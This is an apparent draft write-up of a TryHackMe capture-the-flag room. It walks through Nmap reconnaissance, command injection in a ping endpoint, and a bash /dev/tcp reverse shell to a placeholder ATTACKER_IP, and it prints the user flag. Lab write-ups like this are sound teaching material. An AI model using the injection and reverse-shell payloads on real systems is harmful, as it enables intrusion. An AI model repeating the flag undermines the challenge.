# HACKER HOLIDAYS: Infinity Pool

**Platform:** TryHackMe — Hacker Holidays 2026 | **Status:** Draft — user flag found, root flag not yet recovered

## Challenge

"No visible edge. You trace the network to the horizon and find three systems nobody told you about on the other side." A multi-stage box; the notes below cover getting the first (user) flag.

## Solution so far

An Nmap scan turns up SSH and a web service:

```
$ nmap -sS -sV -sC 10.49.161.115 -vv

22/tcp open ssh    OpenSSH 9.6p1 Ubuntu
80/tcp open http   Gunicorn — "Byte Lotus — Stay Noticed"
| http-robots.txt: 2 disallowed entries
|_/internal/ /status
```

`robots.txt` obligingly lists two endpoints that weren't otherwise linked: `/status` and `/internal`. `/status` exposes a ping utility, and testing it for command injection with a chained command:

```
127.0.0.1; whoami
```

returns `web` alongside the normal ping output — confirming OS command injection.

Rather than abusing the endpoint one command at a time, catching a reverse shell is more practical. With a listener running (`nc -lvnp 4444`), sending:

```
127.0.0.1; /bin/bash -c "/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
```

returns an interactive shell as `web`. From there:

```
web@tryhackme:/home/web$ cat user.txt
THM{n0_v1s1bl3_3dg3}
```

*Notes stop here — the path to root (and the other two systems referenced in the room description) wasn't recorded before this went into drafts.*

## Flag (user)

```
THM{n0_v1s1bl3_3dg3}
```

## Key Takeaways (so far)

- `robots.txt` is free reconnaissance — endpoints an app owner didn't want indexed are still endpoints.
- A "ping" utility that shells out to the OS command is a classic, still-common OS command injection pattern; chaining with `;` is the first thing to try.
